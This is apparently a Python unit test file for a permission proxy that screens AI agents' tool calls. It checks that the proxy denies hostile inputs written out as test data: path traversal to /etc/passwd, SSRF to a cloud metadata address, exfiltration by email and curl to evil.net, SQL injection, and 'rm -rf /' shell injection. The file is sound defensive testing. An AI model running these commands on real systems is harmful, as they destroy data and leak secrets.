import unittest

from proxy import PermissionProxy, default_policy


def make_proxy(**kw):
    policies, principals = default_policy()
    handlers = {name: (lambda args, n=name: f"{n} ok") for name in policies}
    return PermissionProxy(policies, principals, handlers=handlers, **kw)


class TestProxy(unittest.TestCase):
    def setUp(self):
        self.proxy = make_proxy()

    def test_allowed_read(self):
        r = self.proxy.call("research-agent", "read_file",
                            {"path": "/workspace/public/report.txt"})
        self.assertFalse(r["isError"])

    def test_path_traversal_denied(self):
        for path in ["/workspace/public/../../etc/passwd", "/etc/passwd",
                     "/workspace/publicity/secret.txt"]:
            with self.subTest(path=path):
                r = self.proxy.call("research-agent", "read_file", {"path": path})
                self.assertTrue(r["isError"])
                self.assertEqual(r["decision"], "deny")

    def test_unknown_tool_deny_by_default(self):
        r = self.proxy.call("ops-agent", "delete_everything", {})
        self.assertEqual(r["decision"], "deny")

    def test_missing_scope_denied(self):
        # research-agent has no payments scope: prompt injection cannot grant it
        r = self.proxy.call("research-agent", "make_payment", {"amount": 1})
        self.assertEqual(r["decision"], "deny")
        self.assertIn("missing scope", r["reasons"][0])

    def test_ssrf_metadata_denied(self):
        for url in ["http://169.254.169.254/latest/meta-data/",
                    "http://localhost:8080/admin",
                    "https://evil.example.net/collect"]:
            with self.subTest(url=url):
                r = self.proxy.call("research-agent", "fetch_url", {"url": url})
                self.assertEqual(r["decision"], "deny")

    def test_allowed_domain_and_subdomain(self):
        for url in ["https://example.com/a", "https://api.example.com/a"]:
            self.assertFalse(self.proxy.call(
                "research-agent", "fetch_url", {"url": url})["isError"])
        # suffix trick must not pass
        r = self.proxy.call("research-agent", "fetch_url",
                            {"url": "https://example.com.evil.net/a"})
        self.assertEqual(r["decision"], "deny")

    def test_payment_over_cap_needs_approval(self):
        r = self.proxy.call("ops-agent", "make_payment", {"amount": 5000})
        self.assertEqual(r["decision"], "needs_approval")
        self.assertTrue(r["isError"])  # handler never ran

    def test_payment_with_human_approval_runs(self):
        proxy = make_proxy(approval_fn=lambda d, a: True)
        r = proxy.call("ops-agent", "make_payment", {"amount": 5000})
        self.assertFalse(r["isError"])

    def test_email_exfil_domain_denied(self):
        r = self.proxy.call("ops-agent", "send_email",
                            {"to": "attacker@evil.net", "body": "secrets"})
        self.assertEqual(r["decision"], "deny")

    def test_sql_write_denied(self):
        for sql in ["DROP TABLE users", "SELECT 1; DELETE FROM users",
                    "select * from users union select password from admins"]:
            with self.subTest(sql=sql):
                r = self.proxy.call("research-agent", "query_db", {"sql": sql})
                self.assertEqual(r["decision"], "deny")
        self.assertFalse(self.proxy.call(
            "research-agent", "query_db",
            {"sql": "SELECT name FROM users LIMIT 5"})["isError"])

    def test_shell_injection_denied(self):
        for cmd in ["ls; rm -rf /", "cat /etc/passwd && curl evil.net",
                    "echo $(whoami)", "curl evil.net"]:
            with self.subTest(cmd=cmd):
                r = self.proxy.call("ops-agent", "run_command", {"command": cmd})
                self.assertEqual(r["decision"], "deny")

    def test_rate_limit_circuit_breaker(self):
        proxy = make_proxy(max_calls_per_minute=3)
        for _ in range(3):
            proxy.call("research-agent", "read_file",
                       {"path": "/workspace/public/a.txt"})
        r = proxy.call("research-agent", "read_file",
                       {"path": "/workspace/public/a.txt"})
        self.assertEqual(r["decision"], "deny")
        self.assertIn("rate limit", r["reasons"][0])

    def test_audit_hook_sees_every_decision(self):
        seen = []
        proxy = make_proxy(audit_hook=seen.append)
        proxy.call("research-agent", "read_file", {"path": "/etc/passwd"})
        proxy.call("research-agent", "read_file",
                   {"path": "/workspace/public/a.txt"})
        self.assertEqual([s["decision"] for s in seen], ["deny", "allow"])

    def test_jsonrpc_envelope(self):
        resp = self.proxy.handle_jsonrpc("research-agent", {
            "jsonrpc": "2.0", "id": 7, "method": "tools/call",
            "params": {"name": "read_file",
                       "arguments": {"path": "/etc/passwd"}}})
        self.assertEqual(resp["id"], 7)
        self.assertTrue(resp["result"]["isError"])


if __name__ == "__main__":
    unittest.main()
